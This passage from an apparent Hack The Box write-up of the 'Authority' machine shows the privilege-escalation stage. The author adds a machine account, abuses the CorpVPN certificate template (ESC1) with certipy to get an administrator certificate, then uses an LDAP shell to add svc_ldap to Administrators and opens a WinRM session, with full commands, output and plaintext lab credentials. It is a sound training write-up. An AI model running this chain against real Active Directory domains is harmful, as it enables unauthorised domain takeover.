└─$ certipy-ad req -username svc_ldap -password 'lDaP_1n_th3_cle4r!' -target-ip 10.129.43.73 -ca 'AUTHORITY-CA' -template 'CorpVPN' -upn 'administrator@authority.htb'
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 2
[-] Got error while requesting certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
Would you like to save the private key? (y/N): y
[*] Saving private key to '2.key'
[*] Wrote private key to '2.key'
[-] Failed to request certificate
```

- Eror : We dont have access to ask the certificate

We can see that we dont have access.

```
Enrollment Rights:

AUTHORITY.HTB\Domain Computers

AUTHORITY.HTB\Domain Admins

AUTHORITY.HTB\Enterprise Admins
```

- So Either we compromise a Computer Account or We add Computer Acccount to the domain

```
*Evil-WinRM* PS C:\Users\svc_ldap\Desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

- We have privilage to SeMachineAccountPrivilege Add workstations to domain Enable

## ADD COMPUTER addcomputer.py

```
addcomputer.py -method LDAPS -dc-host authority.htb authority.htb/svc_ldap:'lDaP_1n_th3_cle4r!'
```

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ addcomputer.py -method LDAPS -dc-host authority.htb authority.htb/svc_ldap:'lDaP_1n_th3_cle4r!'

Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Successfully added machine account DESKTOP-OK4WW7N9$ with password Q6lavRzY2xsdsFI9e53Auzceh8LSvNrp.
```

- DESKTOP : DESKTOP-OK4WW7N9$ PASSWORD : Q6lavRzY2xsdsFI9e53Auzceh8LSvNrp

### ESC1

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ certipy-ad req -username 'DESKTOP-OK4WW7N9$' -password 'Q6lavRzY2xsdsFI9e53Auzceh8LSvNrp' -target-ip 10.129.43.73 -ca 'AUTHORITY-CA' -template 'CorpVPN' -upn 'administrator@authority.htb'
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 3
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@authority.htb'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

### Error when fetching Ticket

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ certipy-ad auth -pfx 'administrator.pfx' -dc-ip 10.129.43.73

Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@authority.htb'
[*] Using principal: 'administrator@authority.htb'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP(KDC has no support for padata type)
[-] Use -debug to print a stacktrace
[-] See the wiki for more information
```

![Authority(/assets/img/posts/authority/image_9.png)

- Admin is member of DENIED RODC PASSWORD REPLICATION GROUP which maybe cause some issue

https://cicada-8.medium.com/adcs-so-u-got-certificate-now-ive-got-nine-ways-to-abuse-it-861081cff082

## LDAP SHELL certipy -ldap-shell

```
──(kali㉿kali)-[~/htb/authority]
└─$ certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.43.73 -ldap-shell
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@authority.htb'
[*] Connecting to 'ldaps://10.129.43.73:636'
[*] Authenticated to '10.129.43.73' as: 'u:HTB\\Administrator'
Type help for list of commands

# help

 add_computer computer [password] [nospns] - Adds a new computer to the domain with the specified password. If nospns is specified, computer will be created with only a single necessary HOST SPN. Requires LDAPS.
 rename_computer current_name new_name - Sets the SAMAccountName attribute on a computer object to a new value.
 add_user new_user [parent] - Creates a new user.
 add_user_to_group user group - Adds a user to a group.
 change_password user [password] - Attempt to change a given user's password. Requires LDAPS.
 clear_rbcd target - Clear the resource based constrained delegation configuration information.
 disable_account user - Disable the user's account.
 enable_account user - Enable the user's account.
 dump - Dumps the domain.
 search query [attributes,] - Search users and groups by name, distinguishedName and sAMAccountName.
 get_user_groups user - Retrieves all groups this user is a member of.
 get_group_users group - Retrieves all members of a group.
 get_laps_password computer - Retrieves the LAPS passwords associated with a given computer (sAMAccountName).
 grant_control target grantee - Grant full control of a given target object (sAMAccountName) to the grantee (sAMAccountName).
 set_dontreqpreauth user true/false - Set the don't require pre-authentication flag to true or false.
 set_rbcd target grantee - Grant the grantee (sAMAccountName) the ability to perform RBCD to the target (sAMAccountName).
 start_tls - Send a StartTLS command to upgrade from LDAP to LDAPS. Use this to bypass channel binding for operations necessitating an encrypted channel.
 write_gpo_dacl user gpoSID - Write a full control ACE to the gpo for the given user. The gpoSID must be entered surrounding by {}.
 whoami - get connected user
 dirsync - Dirsync requested attributes
 exit - Terminates this session.

# dump
[!] Not implemented

# get_user_groups administrator
CN=Schema Admins,CN=Users,DC=authority,DC=htb
CN=Enterprise Admins,CN=Users,DC=authority,DC=htb
CN=Domain Admins,CN=Users,DC=authority,DC=htb
CN=Group Policy Creator Owners,CN=Users,DC=authority,DC=htb
CN=Denied RODC Password Replication Group,CN=Users,DC=authority,DC=htb
CN=Administrators,CN=Builtin,DC=authority,DC=htb
CN=Remote Management Users,CN=Builtin,DC=authority,DC=htb

# whoami
u:HTB\Administrator

# add_user_to_group svc_ldap Administrators
Adding user: svc_ldap to group Administrators result: OK

#
```

- We cant login to administrator so we added svc_ldap to administartor group and access through winrm

# Root.txt

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ evil-winrm -i 10.129.43.73 -u'svc_ldap' -p 'lDaP_1n_th3_cle4r!'

Evil-WinRM shell v3.7

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\svc_ldap\Documents> whoami /groups

GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes
========================================== ================ ============ ===============================================================
Everyone                                   Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users            Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                     Alias            S-1-5-32-544 Mandatory group, Enabled by default, Enabled group, Group owner
BUILTIN\Users                              Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access    Alias            S-1-5-32-574 Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication           Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level       Label            S-1-16-12288
*Evil-WinRM* PS C:\Users\svc_ldap\Documents> cd C:\Users\Administrator\Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir

    Directory: C:\Users\Administrator\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        11/6/2025   7:01 AM             34 root.txt
```

Summary:

-

SMB/LDAP enumeration, Ansible2john cracking, Kerberos delegation and svc_ldap WinRM to PWNED!.
